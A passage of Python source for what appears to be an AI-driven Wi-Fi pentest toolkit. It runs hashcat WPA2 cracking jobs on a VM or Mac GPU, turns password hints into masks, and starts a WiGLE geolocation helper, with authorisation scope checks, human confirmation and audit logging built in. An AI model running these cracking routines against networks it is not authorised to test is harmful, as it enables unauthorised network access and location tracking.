    key, and distributes total_budget (0 = unlimited) across phases with an optional per-phase cap
    (0 = none). hashcat_bin/hc_opts let the Mac backend point at its own hashcat + Metal device flags.
    When the plan has an essid_seed phase, seed_words are written to "$SEED" for it to use."""
    calls = "\n".join(f'phase {shlex.quote(name)} {spec}' for name, spec in plan)
    seed_setup = ""
    if seed_words:
        seed_setup = "printf '%s\\n' " + " ".join(shlex.quote(w) for w in seed_words) + ' > "$SEED"\n'
    driver = r'''set +e
umask 077
JOB=@JOB@
CAP=@CAP@
TB=@TB@
PC=@PC@
HC=@HC@
HCOPTS="@HCOPTS@"
SEED="$JOB/seed.txt"
case "$CAP" in
  *.22000) H="$CAP" ;;
  *) H="$JOB/hash.22000"; hcxpcapngtool -o "$H" "$CAP" >/dev/null 2>&1 ;;
esac
echo "$H" > "$JOB/hashpath"
if [ ! -s "$H" ]; then echo NOHASH > "$JOB/state"; exit 0; fi
POT="$JOB/pot"; OUT="$JOB/cracked.txt"; : > "$JOB/log"
@SEED_SETUP@echo running > "$JOB/state"
START=$(date +%s)
phase(){
  [ "$(cat "$JOB/state" 2>/dev/null)" = running ] || return 0
  NAME="$1"; shift
  echo "$NAME" > "$JOB/phase"
  RT=0
  if [ "$TB" -gt 0 ]; then EL=$(( $(date +%s) - START )); RT=$(( TB - EL )); if [ "$RT" -le 0 ]; then echo budget_exhausted > "$JOB/state"; return 0; fi; fi
  if [ "$PC" -gt 0 ] && { [ "$RT" -eq 0 ] || [ "$PC" -lt "$RT" ]; }; then RT="$PC"; fi
  RTF=""; [ "$RT" -gt 0 ] && RTF="--runtime $RT"
  echo "=== phase $NAME runtime=${RT} ===" >> "$JOB/log"
  "$HC" -m 22000 --potfile-path "$POT" -o "$OUT" --quiet $HCOPTS $RTF "$@" >> "$JOB/log" 2>&1
  if "$HC" -m 22000 --potfile-path "$POT" "$H" --show 2>/dev/null | grep -q ':'; then echo cracked > "$JOB/state"; fi
}
@CALLS@
if [ "$(cat "$JOB/state" 2>/dev/null)" = running ]; then
  if [ "$TB" -gt 0 ] && [ "$(( $(date +%s) - START ))" -ge "$TB" ]; then
    echo budget_exhausted > "$JOB/state"
  else echo done > "$JOB/state"; fi
fi
exit 0
'''
    for k, v in {"@JOB@": shlex.quote(jobdir), "@CAP@": _vm_token(cap), "@TB@": str(int(total_budget)),
                 "@PC@": str(int(phase_cap)), "@HC@": shlex.quote(hashcat_bin), "@HCOPTS@": hc_opts,
                 "@SEED_SETUP@": seed_setup, "@CALLS@": calls}.items():
        driver = driver.replace(k, v)
    jq = shlex.quote(jobdir)
    # setsid gives the job its own process group (clean cancel) but macOS has no setsid — fall back
    # to a plain background nohup there. $! is the driver pid either way (also the pgid under setsid).
    launch = ("set +e\numask 077\n"
              f"mkdir -p {jq}\n"
              f"cat > {jq}/driver.sh <<'AUNDA_DRIVER_EOF'\n{driver}\nAUNDA_DRIVER_EOF\n"
              f"cd {jq}\n"
              f"if command -v setsid >/dev/null 2>&1; then setsid nohup bash {jq}/driver.sh </dev/null >/dev/null 2>&1 &\n"
              f"else nohup bash {jq}/driver.sh </dev/null >/dev/null 2>&1 & fi\n"
              f"echo $! > {jq}/pgid\n"
              "echo STARTED\n")
    return launch


def _parse_show(block):
    """hashcat -m 22000 --show prints '<hash>:<password>'; the hash itself has no ':', so the
    password is everything after the FIRST ':'. The ESSID is the 4th '*'-field of the hash, hex."""
    keys = []
    for line in block:
        line = line.strip()
        if ":" not in line:
            continue
        hash_part, password = line.split(":", 1)
        essid = ""
        # 22000 hash: WPA*TYPE*PMKID-or-MIC*MAC_AP*MAC_STA*ESSID_HEX*... -> ESSID is field #5
        parts = hash_part.split("*")
        if len(parts) >= 6 and parts[5]:
            try:
                essid = bytes.fromhex(parts[5]).decode("utf-8", "replace")
            except ValueError:
                essid = ""
        keys.append({"essid": essid, "password": password})
    return keys


# ---- crack backend: VM (CPU, over SSH) vs Mac host (GPU via hashcat's Metal backend) -----------
# Capture always happens in the VM (needs Linux monitor-mode + the USB adapter); cracking is pure
# offline math on the captured file, so it can run on the Mac's GPU instead of the VM's CPU — much
# faster. backend='mac' scp's the capture out of the VM and runs the Mac's hashcat locally.

def _crack_base(backend):
    """Where a crack job's files live on the chosen backend."""
    return os.path.expanduser("~/.aunda/crack") if backend == "mac" else _WIFI_CAP_DIR


def _crack_jobdir(run_id, backend="vm"):
    if not re.fullmatch(r"[0-9a-f]{6,32}", run_id or ""):
        return None
    return f"{_crack_base(backend)}/crack-{run_id}"


def _mac_hashcat(ctx):
    def cfg(k, d=""):
        try:
            return (ctx.get_config(k, default=d) if ctx else d) or d
        except Exception:
            return d
    bin_ = cfg("mac_hashcat", "") or os.environ.get("AUNDA_MAC_HASHCAT") or "hashcat"
    # Default to OpenCL on the Apple GPU (--backend-ignore-metal): Homebrew hashcat 8.0.0's Metal
    # backend fails to build the -m 22000 kernel (inc_vendor.h include-path bug), while OpenCL drives
    # the same GPU fine. Override via mac_hashcat_opts / AUNDA_MAC_HC_OPTS once Metal is fixed
    # (e.g. '--backend-ignore-opencl' to force Metal).
    opts = cfg("mac_hashcat_opts", "") or os.environ.get("AUNDA_MAC_HC_OPTS") or "--backend-ignore-metal"
    return bin_, opts


def _crack_exec(ctx, backend, script, timeout):
    """Run a crack-control script on the chosen backend: locally on the Mac, or in the VM over SSH."""
    if backend == "mac":
        return subprocess.run(["bash", "-lc", script], text=True, capture_output=True, timeout=timeout)
    return _ssh_exec(ctx, script, timeout)


def _scp_from_vm(ctx, remote_path, local_path, timeout=120):
    """Copy a capture out of the VM to the Mac (for backend='mac'). Returns (ok, detail)."""
    try:
        Path(local_path).parent.mkdir(parents=True, exist_ok=True)
        cmd = ["scp", "-i", _ssh_key(ctx), "-o", "BatchMode=yes", "-o", "StrictHostKeyChecking=accept-new",
               "-o", "ConnectTimeout=10", f"{_ssh_target(ctx)}:{remote_path}", local_path]
        proc = subprocess.run(cmd, text=True, capture_output=True, timeout=timeout)
        if proc.returncode == 0 and Path(local_path).exists():
            return True, "copied"
        return False, (proc.stderr or proc.stdout or "scp failed").strip()[-200:]
    except Exception as exc:
        return False, str(exc)


def _crack_status_script(jobdir, hashcat_bin="hashcat"):
    jq = shlex.quote(jobdir)
    hc = shlex.quote(hashcat_bin)
    return (f'JOB={jq}\n'
            f'echo "STATE=$(cat "$JOB/state" 2>/dev/null)"\n'
            f'echo "PHASE=$(cat "$JOB/phase" 2>/dev/null)"\n'
            f'PG=$(cat "$JOB/pgid" 2>/dev/null)\n'
            f'if [ -n "$PG" ] && kill -0 "$PG" 2>/dev/null; then echo "ALIVE=yes"; else echo "ALIVE=no"; fi\n'
            f'H=$(cat "$JOB/hashpath" 2>/dev/null)\n'
            f'echo "SHOW:"\n'
            f'[ -n "$H" ] && {hc} -m 22000 --potfile-path "$JOB/pot" "$H" --show 2>/dev/null | head -10\n'
            f'echo "ENDSHOW"\n'
            f'echo "LOGTAIL:"; tail -4 "$JOB/log" 2>/dev/null; echo "ENDLOG"\n')


def _crack_read_status(ctx, jobdir, backend="vm", hashcat_bin="hashcat", timeout=30):
    proc = _crack_exec(ctx, backend, _crack_status_script(jobdir, hashcat_bin), timeout)
    sout = proc.stdout or ""
    fields, show, grab_show = {}, [], False
    for line in sout.splitlines():
        if line.strip() == "SHOW:":
            grab_show = True
            continue
        if line.strip() == "ENDSHOW":
            grab_show = False
            continue
        if grab_show:
            show.append(line)
        elif "=" in line and line.split("=", 1)[0] in ("STATE", "PHASE", "ALIVE"):
            k, v = line.split("=", 1)
            fields[k] = v.strip()
    return fields, _parse_show(show), sout


def _crack_backend(args):
    b = (args.get("backend") or "mac").strip().lower()
    if b not in ("vm", "mac"):
        raise ValueError("backend must be mac or vm; do not silently switch backends")
    return b


def _crack_backend_setup(ctx, backend, args):
    """Resolve (hashcat_bin, hc_opts, wordlist, rule) for the backend. The Mac host uses its own
    hashcat + Metal device flags and its own wordlist/rule paths; the VM uses Kali's."""
    def cfg(k, d):
        try:
            return (ctx.get_config(k, default=d) if ctx else d) or d
        except Exception:
            return d
    if backend == "mac":
        hashcat_bin, hc_opts = _mac_hashcat(ctx)
        wordlist = (args.get("wordlist") or cfg("mac_wordlist", "~/wordlists/rockyou.txt")).strip()
        rule = (args.get("rule") or cfg("mac_rule", "/opt/homebrew/share/hashcat/rules/best64.rule")).strip()
    else:
        hashcat_bin, hc_opts = "hashcat", ""
        wordlist = (args.get("wordlist") or "~/wordlists/rockyou.txt").strip()
        rule = (args.get("rule") or "/usr/share/hashcat/rules/best64.rule").strip()
    return hashcat_bin, hc_opts, wordlist, rule


def _human_eta(seconds):
    if seconds is None:
        return "unknown"
    if seconds > 10 * 365 * 86400:
        return "infeasible (>10y)"
    for unit, size in (("y", 365 * 86400), ("d", 86400), ("h", 3600), ("m", 60)):
        if seconds >= size:
            return f"~{seconds / size:.1f}{unit}"
    return f"~{max(1, int(seconds))}s"


def _phase_keyspace(name, wl_lines, rule_count, seed_count):
    """Candidate count for a phase (approx). Returns None when it cannot be known (e.g. no wordlist)."""
    wl = wl_lines or 0
    rc = rule_count or 1
    if name == "wordlist":
        return wl or None
    if name == "rules":
        return wl * rc or None
    if name == "essid_seed":
        return (seed_count or 0) * rc or None
    if name == "combinator":
        return wl * wl or None
    if name == "phone_th":
        return 10 ** 9
    if name.startswith("digits"):
        return 10 ** int(name[len("digits"):] or 8)
    if name == "vendor_hex10":
        return 16 ** 10
    if name == "vendor_hex8":
        return 16 ** 8
    if name in ("vendor_upper8", "lower8"):
        return 26 ** 8
    if name == "loweralnum8":
        return 36 ** 8
    if name == "mixed9":
        return 26 * (26 ** 6) * 100
    return None


_SPEED_RE = re.compile(r"Speed\.[#\d.]*:\s*([\d.]+)\s*([kMGT]?)H/s", re.I)
_SPEED_MUL = {"": 1, "k": 1e3, "m": 1e6, "g": 1e9, "t": 1e12}


def _parse_hashrate(text):
    """Sum the per-device 'Speed...: N kH/s' lines from `hashcat -b -m 22000` into H/s."""
    total = 0.0
    for num, unit in _SPEED_RE.findall(text or ""):
        total += float(num) * _SPEED_MUL.get(unit.lower(), 1)
    return total or None


def _crack_methods(ctx, backend, hashcat_bin, hc_opts, wordlist, rule, essid, digit_lengths, order):
    """Benchmark the backend's WPA2 hashrate, then return each candidate method with its keyspace and
    a predicted ETA = keyspace / rate (the model predicts time from benchmark ÷ keyspace)."""
    wl_q, rule_q, hc_q = _vm_token(wordlist), _vm_token(rule), shlex.quote(hashcat_bin)
    script = (f'echo BENCH:; {hc_q} -b -m 22000 --quiet {hc_opts} 2>/dev/null | grep -iE "^Speed"; echo ENDBENCH\n'
              f'echo "WLN=$(wc -l < {wl_q} 2>/dev/null | tr -d \' \')"\n'
              f'echo "RULEN=$(wc -l < {rule_q} 2>/dev/null | tr -d \' \')"\n')
    proc = _crack_exec(ctx, backend, script, 240)
    out = proc.stdout or ""
    rate = _parse_hashrate(out)
    def _int(tag):
        m = re.search(rf"{tag}=(\d+)", out)
        return int(m.group(1)) if m else 0
    wl_lines, rule_count = _int("WLN"), _int("RULEN")
    seed_count = len(_essid_seed_words(essid))
    tokens = order or _DEFAULT_PHASE_ORDER
    plan = _crack_plan("auto", wordlist, rule, "", digit_lengths, tokens, essid)
    methods = []
    for name, _spec in plan:
        ks = _phase_keyspace(name, wl_lines, rule_count, seed_count)
        eta = (ks / rate) if (ks and rate) else None
        methods.append({"method": name, "keyspace": ks,
                        "eta_seconds": None if eta is None else int(eta), "eta": _human_eta(eta)})
    return {"backend": backend, "hashrate_hs": int(rate) if rate else None,
            "wordlist_lines": wl_lines or None, "rule_count": rule_count or None,
            "methods": methods, "auto": "runs the methods in order, stops at the first hit",
            "custom": "pass attack='mask' with your own `mask`",
            "note": None if rate else "benchmark unavailable (hashcat not reachable on this backend?)"}


# ---- hints -> a concrete, narrowed attack (the "ask first" best practice) ------------------
# Human answers ("8 chars, lowercase+digits, starts with Jpn, ends 19") become a precise mask or a
# targeted wordlist, which shrinks the keyspace (and the ETA) by orders of magnitude vs brute force.

_CHARSET = {"digit": ("?d", 10), "lower": ("?l", 26), "upper": ("?u", 26), "symbol": ("?s", 33)}


def _norm_words(words):
    """Dedupe word hints, keeping order, and add a lowercased variant of each (rules re-case them)."""
    out, seen = [], set()
    for w in (words or []):
        for v in (str(w).strip(), str(w).strip().lower()):
            if v and v not in seen:
                seen.add(v)
                out.append(v)
    return out


def _mask_escape(s):
    return (s or "").replace("?", "??")   # a literal '?' in a hashcat mask is '??'


def _backend_hashrate(ctx, backend, hashcat_bin, hc_opts, timeout=240):
    """WPA2 hashrate (H/s) of the backend via `hashcat -b -m 22000`, or None if unavailable."""
    hc = shlex.quote(hashcat_bin)
    proc = _crack_exec(ctx, backend, f'{hc} -b -m 22000 --quiet {hc_opts} 2>/dev/null | grep -iE "^Speed"', timeout)
    return _parse_hashrate(proc.stdout or "")


def _advise_from_hints(hints):
    """Use remembered facts without silently changing lengths or inventing a vendor shape."""
    h = dict(hints or {})
    for key in ("length", "length_min", "length_max"):
        if key in h and (isinstance(h[key], bool) or not isinstance(h[key], int)
                         or not 8 <= h[key] <= 63):
            raise ValueError(f"{key} must be an integer between 8 and 63; clarify the remembered length")
    lo, hi = h.get("length_min"), h.get("length_max")
    if lo is not None and hi is not None and lo > hi:
        raise ValueError("length_min exceeds length_max; clarify the range")
    length = h.get("length")
    if length is not None and ((lo is not None and length < lo) or (hi is not None and length > hi)):
        raise ValueError("exact length conflicts with the remembered range")
    prefix, suffix = str(h.get("prefix") or ""), str(h.get("suffix") or "")
    if h.get("is_phone_th"):
        if length not in (None, 10) or (lo is not None and lo > 10) or (hi is not None and hi < 10):
            raise ValueError("phone hint conflicts with the remembered length")
        if prefix and not prefix.startswith("0"):
            raise ValueError("phone hint conflicts with the remembered prefix")
        if any(c not in "0123456789" for c in prefix + suffix):
            raise ValueError("phone hint conflicts with non-digit prefix/suffix")
        h["charset"], length, prefix = ["digit"], 10, prefix or "0"
    charset = list(dict.fromkeys(h.get("charset") or []))
    if any(c not in _CHARSET for c in charset):
        raise ValueError("unknown charset; clarify the character types")
    if length is None and lo is not None and lo == hi:
        length = lo
    if length is not None and len(prefix) + len(suffix) > length:
        raise ValueError("prefix plus suffix exceeds total length; clarify overlapping/incorrect hints")
    if charset and length is not None:
        if not (prefix + suffix).isascii():
            raise ValueError("non-ASCII remembered text needs a wordlist plan, not a byte-mask length guess")
        mid = length - len(prefix) - len(suffix)
        if len(charset) == 1:
            ph, size, cs = _CHARSET[charset[0]][0], _CHARSET[charset[0]][1], ""
        else:
            cs = "".join(_CHARSET[c][0] for c in charset)
            ph, size = "?1", sum(_CHARSET[c][1] for c in charset)
        rec = {"attack": "mask", "mask": _mask_escape(prefix) + ph * mid + _mask_escape(suffix),
               "keyspace": size ** mid,
               "why": f"exact length {length}; unknown positions use {'+'.join(charset)}; literal prefix/suffix preserved"}
        if cs:
            rec["mask_charset"] = cs
        return rec
    words = _norm_words(h.get("words"))
    rec = {"attack": "auto", "phase_order": (["essid_seed"] if words else []) + ["wordlist", "rules"],
           "keyspace": None, "why": "bounded dictionary/rules search; no unconstrained brute-force phases"}
    if words:
        rec["words"] = words
    notes = []
    if length is not None:
        notes.append("exact length remembered but character set unknown; dictionary candidates are not length-filtered")
    if lo is not None or hi is not None:
        notes.append("length range retained as context; this is not exhaustive across that range; choose an exact length for a mask")
    if prefix or suffix:
        notes.append("remembered prefix/suffix are context only in this dictionary plan; candidates are not filtered by them")
    if h.get("brand"):
        notes.append("router brand is context only; no vendor password shape has been established")
    if notes:
        rec["note"] = "; ".join(notes)
    return rec


def _crack_input_digest(ctx, backend, capture):
    path = shlex.quote(capture)
    sha = 'shasum -a 256' if backend == 'mac' else 'sha256sum'
    validate = """LC_ALL=C awk -F'[*]' 'NF == 9 && $1 == "WPA" && ($2 == "01" || $2 == "02") && length($3) == 32 && $3 !~ /[^[:xdigit:]]/ && length($4) == 12 && $4 !~ /[^[:xdigit:]]/ && length($5) == 12 && $5 !~ /[^[:xdigit:]]/ {found=1} END {exit !found}'"""
    result = _crack_exec(ctx, backend,
                         f"test -s {path} && {validate} {path} && {sha} {path}", 30)
    digest = (result.stdout or '').split()
    if result.returncode or not digest or not re.fullmatch('[0-9a-fA-F]{64}', digest[0]):
        raise ValueError('capture_22000 is missing, empty or invalid; no ready plan created')
    return digest[0].lower()


def _verified_crack_input(ctx, backend, capture, is_local):
    """Stage existing hash evidence before offering a plan; no capture or cracking."""
    if not capture.endswith('.22000'):
        raise ValueError('use verified capture_22000 from wifi_capture, not raw .cap/.pcapng; verify evidence before proposing a plan')
    if backend == 'mac' and not is_local:
        directory = Path.home() / '.aunda' / 'evidence'
        directory.mkdir(parents=True, exist_ok=True, mode=0o700)
        staged = str(directory / (uuid.uuid4().hex + '.22000'))
        ok, reason = _scp_from_vm(ctx, capture, staged)
        if not ok:
            raise ValueError('hash could not be staged from the VM: ' + str(reason))
        capture = staged
        os.chmod(capture, 0o600)
    return capture, _crack_input_digest(ctx, backend, capture)


def wifi_crack(ctx, args, session_id="", **kwargs):
    """Offline-crack a captured handshake/PMKID, detached, on a chosen backend (VM=CPU or Mac=GPU).
    No radio, no root. Staged `auto` plan by default; default budget is 30 minutes; explicit unlimited must be confirmed; poll/cancel anytime."""
    action = (args.get("action") or "start").strip().lower()
    if action not in ("start", "status", "cancel", "methods", "advise"):
        action = "start"
    try:
        backend = _crack_backend(args)
    except ValueError as exc:
        return json.dumps({"error": str(exc)})

    # ---- turn clarifying answers (hints) into a narrowed attack + its predicted ETA ----
    if action == "advise":
        try:
            hashcat_bin, hc_opts, _wl, _rule = _crack_backend_setup(ctx, backend, args)
            rec = _advise_from_hints(args.get("hints") or {})
            cap = (args.get("capture") or "").strip()
            if not cap:
                return json.dumps({"error": "advise needs the verified capture path to bind the plan to its evidence"})
            if backend == "vm":
                ok_vm, detail = _vm_reachable(ctx)
                if not ok_vm:
                    return json.dumps({"error": f"Kali VM unreachable — {detail}"})
            cap, evidence_digest = _verified_crack_input(ctx, backend, cap, bool(args.get('capture_is_local')))
            rate = _backend_hashrate(ctx, backend, hashcat_bin, hc_opts)
            if not rate or rate <= 0:
                return json.dumps({"error": "backend benchmark unavailable; no ready compute device/speed verified; do not start or install runtimes automatically",
                                   "backend": backend, "backend_ready": False})
            budget = int(args.get("max_runtime", 1800))
            phase_budget = int(args.get("phase_runtime", 600))
            if budget < 0 or (0 < budget < 30) or phase_budget < 0:
                raise ValueError("invalid time budget: total is 0 (explicit unlimited) or at least 30 seconds; phase budget cannot be negative")
            if budget and (phase_budget == 0 or phase_budget > budget):
                phase_budget = budget
            rec.update(backend=backend, backend_ready=True, hashrate_hs=int(rate),
                       max_runtime=budget, phase_runtime=phase_budget, plan_id=uuid.uuid4().hex[:8])
            rec["eta_seconds"] = int(rec["keyspace"] / rate) if rec.get("keyspace") else None
            rec["eta"] = _human_eta(rec["keyspace"] / rate) if rec.get("keyspace") else "unknown: dictionary/rules candidate count not measured"
            rec["coverage"] = ("partial within time budget" if budget and rec.get("keyspace", 0)
                               and rec["keyspace"] / rate > budget else "only the selected candidate plan; not proof of password strength")
            start = {k: args[k] for k in ("capture", "capture_is_local", "essid", "wordlist", "rule") if k in args}
            start.update(capture=cap, capture_is_local=(backend == 'mac'), capture_sha256=evidence_digest)
            start.update({k: rec[k] for k in ("backend", "attack", "mask", "mask_charset", "phase_order", "words",
                                             "max_runtime", "phase_runtime") if k in rec})
            rec["start_args"] = start
            rec["next"] = ("Show plan_id, remembered facts/unknowns, why, note, measured speed, eta and time budget. "
                           "Request the native confirmation menu with this plan_id. A submitted Start answer "
                           "is human confirmation even in this turn; do not ask again in chat. "
                           "Only after confirmation call action='start' with exactly start_args.")
            return json.dumps(rec, ensure_ascii=False)
        except Exception as exc:
            return json.dumps({"error": str(exc)})

    # ---- predict methods + ETA for the chosen backend ----
    if action == "methods":
        try:
            hashcat_bin, hc_opts, wordlist, rule = _crack_backend_setup(ctx, backend, args)
            essid = (args.get("essid") or "").strip()
            digit_lengths = [int(args["digit_len"])] if args.get("digit_len") is not None else _DEFAULT_DIGIT_LENGTHS
            order = args.get("phase_order")
            if isinstance(order, str):
                order = [t.strip() for t in re.split(r"[,\s]+", order) if t.strip()]
            if backend == "vm":
                ok_vm, detail = _vm_reachable(ctx)
                if not ok_vm:
                    return json.dumps({"error": f"Kali VM unreachable — {detail}"})
            return _crack_methods_json(ctx, backend, hashcat_bin, hc_opts, wordlist, rule, essid, digit_lengths, order)
        except Exception as exc:
            return json.dumps({"error": str(exc)})

    # ---- poll / stop an existing detached job ----
    if action in ("status", "cancel"):
        run_id = (args.get("run_id") or "").strip().lower()
        jobdir = _crack_jobdir(run_id, backend)
        if not jobdir:
            return json.dumps({"error": "status/cancel needs the run_id returned by action='start'."})
        hashcat_bin, hc_opts, _wl, _rule = _crack_backend_setup(ctx, backend, args)
        if backend == "vm":
            ok_vm, detail = _vm_reachable(ctx)
            if not ok_vm:
                return json.dumps({"error": f"Kali VM unreachable — {detail}", "run_id": run_id})
        if action == "cancel":
            jq = shlex.quote(jobdir)
            # cross-platform: kill the process group (setsid case) AND the driver + its children
            _crack_exec(ctx, backend,
                        (f'PG=$(cat {jq}/pgid 2>/dev/null); if [ -n "$PG" ]; then kill -TERM -"$PG" 2>/dev/null; '
                         f'pkill -TERM -P "$PG" 2>/dev/null; kill -TERM "$PG" 2>/dev/null; fi; '
                         f'echo canceled > {jq}/state; echo CANCELED'), 30)
            _audit(ctx, {"ts": time.time(), "run_id": run_id, "session_id": session_id,
                         "event": "wifi_crack", "backend": backend, "status": "canceled"})
            return json.dumps({"run_id": run_id, "backend": backend, "state": "canceled",
                               "message": "Crack job signalled to stop."})
        fields, keys, raw = _crack_read_status(ctx, jobdir, backend, hashcat_bin)
        return json.dumps({"run_id": run_id, "backend": backend, "state": fields.get("STATE") or "unknown",
                           "phase": fields.get("PHASE") or None, "alive": fields.get("ALIVE") == "yes",
                           "cracked": bool(keys), "keys": keys, "raw_tail": raw.strip()[-400:]},
                          ensure_ascii=False)

    # ---- start a new detached job ----
    run_id = uuid.uuid4().hex[:12]
    try:
        cap = (args.get("capture") or "").strip()
        mask = args.get("mask") or ""   # leading/trailing spaces may be literal password characters
        mask_charset = (args.get("mask_charset") or "").strip()   # custom set #1 for attack='mask'
        essid = (args.get("essid") or "").strip()   # seeds the essid_seed phase; optional
        words = args.get("words")                    # extra seed words (owner/context) for essid_seed
        if isinstance(words, str):
            words = [w for w in re.split(r"[,\n]+", words) if w.strip()]
        extra_words = _norm_words(words)
        capture_is_local = bool(args.get("capture_is_local", False))
        if args.get('capture_sha256') and _crack_input_digest(ctx, backend, cap) != args['capture_sha256']:
            raise ValueError('capture changed after advice; create and confirm a fresh plan before starting')
        hashcat_bin, hc_opts, wordlist, rule = _crack_backend_setup(ctx, backend, args)
        # digit lengths: an explicit digit_len means just that length; otherwise auto tries 8-10.
        digit_lengths = [int(args["digit_len"])] if args.get("digit_len") is not None else _DEFAULT_DIGIT_LENGTHS
        attack = (args.get("attack") or "auto").strip().lower()
        if attack not in ("auto", "wordlist", "rules", "mask", "combinator"):
            attack = "auto"
        # runtime: default is 30 minutes; explicit 0 is unlimited and must be confirmed in the plan.
        max_runtime = int(args.get("max_runtime", 1800))
        if max_runtime < 0 or 0 < max_runtime < 30:
            raise ValueError("max_runtime must be 0 (explicit unlimited) or at least 30 seconds")
        # per-phase cap keeps a staged/unlimited run moving past an infeasible phase; 0 = none.
        phase_runtime = int(args.get("phase_runtime", 600) or 0)
        if phase_runtime < 0:
            raise ValueError("phase_runtime cannot be negative")
        initial_wait = max(0, min(int(args.get("initial_wait", 15) or 0), 120))
        order = args.get("phase_order")
        if isinstance(order, str):
            order = [t.strip() for t in re.split(r"[,\s]+", order) if t.strip()]
        if not cap:
            return json.dumps({"error": "capture (path to a .cap or .22000) is required", "run_id": run_id})
        if attack == "mask" and not mask:
            return json.dumps({"error": "attack='mask' needs a `mask`, e.g. '?d?d?d?d?d?d?d?d' (8 digits) or "
                               "'?u?l?l?l?l?l?d?d'. WPA2 brute-force is only feasible for short/patterned keys.",
                               "run_id": run_id})
        plan = _crack_plan(attack, wordlist, rule, mask, digit_lengths, order, essid, extra_words, mask_charset)
        if not plan:
            return json.dumps({"error": f"no crack phases resolved for attack='{attack}'", "run_id": run_id})

        jobdir = _crack_jobdir(run_id, backend)
        # The Mac backend cracks a LOCAL copy of the capture; fetch it out of the VM first (unless the
        # caller says the path is already on the Mac). The VM backend uses the in-VM path as-is.
        if backend == "mac" and not capture_is_local:
            ok_vm, detail = _vm_reachable(ctx)
            if not ok_vm:
                return json.dumps({"error": f"Kali VM unreachable (needed to copy the capture to the Mac) — {detail}",
                                   "run_id": run_id})
            local_cap = f"{jobdir}/{os.path.basename(cap) or 'capture'}"
            ok_cp, why = _scp_from_vm(ctx, cap, local_cap)
            if not ok_cp:
                return json.dumps({"error": f"could not copy the capture from the VM to the Mac: {why}",
                                   "run_id": run_id})
            cap = local_cap
        elif backend == "vm":
            ok_vm, detail = _vm_reachable(ctx)
            if not ok_vm:
                return json.dumps({"error": f"Kali VM unreachable — not run. {detail}", "run_id": run_id})

        seed_words = (_essid_seed_words(essid) + extra_words) if any(n == "essid_seed" for n, _ in plan) else None
        launch = _crack_launch_script(jobdir, cap, max_runtime, phase_runtime, plan, seed_words,
                                      hashcat_bin, hc_opts)
        proc = _crack_exec(ctx, backend, launch, 60)
        if "STARTED" not in (proc.stdout or ""):
            return json.dumps({"error": f"could not launch the crack job on backend '{backend}'.",
                               "run_id": run_id, "detail": (proc.stderr or proc.stdout or "").strip()[-300:]})

        # Briefly poll so an instant wordlist hit (or a missing-hash error) comes back in this call;
        # long runs return 'running' and are polled later with action='status'.
        fields, keys, raw = {}, [], ""
        deadline = time.time() + initial_wait
        while True:
            fields, keys, raw = _crack_read_status(ctx, jobdir, backend, hashcat_bin)
            if fields.get("STATE") in ("cracked", "done", "budget_exhausted", "canceled", "NOHASH") or time.time() >= deadline:
                break
            time.sleep(min(5, max(1, initial_wait // 3)))
        state = fields.get("STATE") or "running"
        record = {"run_id": run_id, "session_id": session_id, "event": "wifi_crack", "capture": cap,
                  "attack": attack, "phases": [n for n, _ in plan], "wordlist": wordlist,
                  "max_runtime": max_runtime or "unlimited", "phase_runtime": phase_runtime or "none",
                  "backend": backend, "runs_on": _runs_on(ctx, "mac" if backend == "mac" else "vm"),
                  "device": "Mac GPU" if backend == "mac" else "Kali VM (CPU)",
                  "jobdir": jobdir, "state": state, "phase": fields.get("PHASE") or None,
                  "cracked": bool(keys), "keys": keys, "ts": time.time()}
        if state == "NOHASH":
            record["error"] = f"No crackable hash from {cap} (no handshake/PMKID captured?)."
        elif not keys and ("No devices found" in raw or "No backend" in raw):
            # hashcat has no compute device on this backend — it never actually ran. On a headless
            # Kali VM that means no OpenCL CPU runtime; install one (e.g. pocl-opencl-icd), or crack
            # on the Mac GPU with backend='mac'.
            record["state"] = "no_device"
            record["error"] = (f"hashcat found no compute device on backend '{backend}', so nothing was "
                               "cracked. Stop and verify a working backend with the operator; do not install "
                               "runtimes or change backends automatically.")
        elif state == "running":
            record["message"] = (f"Crack running detached on the {record['device']}. Poll with "
                                  f"wifi_crack(action='status', run_id='{run_id}', backend='{backend}'), "
                                  "or stop with action='cancel'.")
        _save_artifact(ctx, session_id, {k: v for k, v in record.items() if k != "keys"})
        _audit(ctx, {"ts": record["ts"], "run_id": run_id, "session_id": session_id, "event": "wifi_crack",
                     "capture": cap, "backend": backend, "state": state, "cracked": bool(keys)})
        return json.dumps(record, ensure_ascii=False)
    except subprocess.TimeoutExpired:
        return json.dumps({"error": "transport timed out launching the crack; check the backend.", "run_id": run_id})
    except Exception as exc:
        return json.dumps({"error": str(exc), "run_id": run_id})


def _crack_methods_json(ctx, backend, hashcat_bin, hc_opts, wordlist, rule, essid, digit_lengths, order):
    return json.dumps(_crack_methods(ctx, backend, hashcat_bin, hc_opts, wordlist, rule,
                                     essid, digit_lengths, order), ensure_ascii=False)


# ---- wifi: geolocate an authorized BSSID (WiGLE) -------------------------------------------
# Look up the physical location of a BSSID from WiGLE's wardriving database. Gated the same way as
# capture: the BSSID must already be in wifi-scope, so this cannot geolocate an arbitrary MAC — a
# privacy guard, not just an auth one. Honours the external-data mode (off = refuse, like cve_lookup).

def _external_mode(ctx):
    m = (os.environ.get("AUNDA_EXTERNAL") or "").strip().lower()
    if not m:
        try:
            m = Path(os.path.expanduser("~/.aunda/external")).read_text().strip().lower()
        except Exception:
            m = ""
    return m or "full"


def _wigle_creds(ctx):
    def cfg(k):
        try:
            return (ctx.get_config(k, default="") if ctx else "") or ""
        except Exception:
            return ""
    name = (cfg("wigle_api_name") or os.environ.get("WIGLE_API_NAME") or "").strip()
    token = (cfg("wigle_api_token") or os.environ.get("WIGLE_API_TOKEN") or "").strip()
    if not (name and token):
        combo = (cfg("wigle_api_key") or os.environ.get("WIGLE_API_KEY") or "").strip()
        if ":" in combo:
            name, token = (p.strip() for p in combo.split(":", 1))
    return name, token


def _wigle_lookup(name, token, bssid, timeout=20):
    url = "https://api.wigle.net/api/v2/network/search?" + urllib.parse.urlencode({"netid": bssid.upper()})
    auth = base64.b64encode(f"{name}:{token}".encode()).decode()
    req = urllib.request.Request(url, headers={"Authorization": f"Basic {auth}", "Accept": "application/json"})
    with urllib.request.urlopen(req, timeout=timeout) as resp:
        return json.loads(resp.read().decode("utf-8", "replace"))


def wifi_locate(ctx, args, session_id="", **kwargs):
    """Geolocate an AUTHORIZED BSSID (must be in wifi-scope) via the WiGLE API. Returns lat/long +
    a map link, or a clear reason it could not (out of scope, offline mode, no creds, not found)."""
    run_id = uuid.uuid4().hex[:12]
    try:
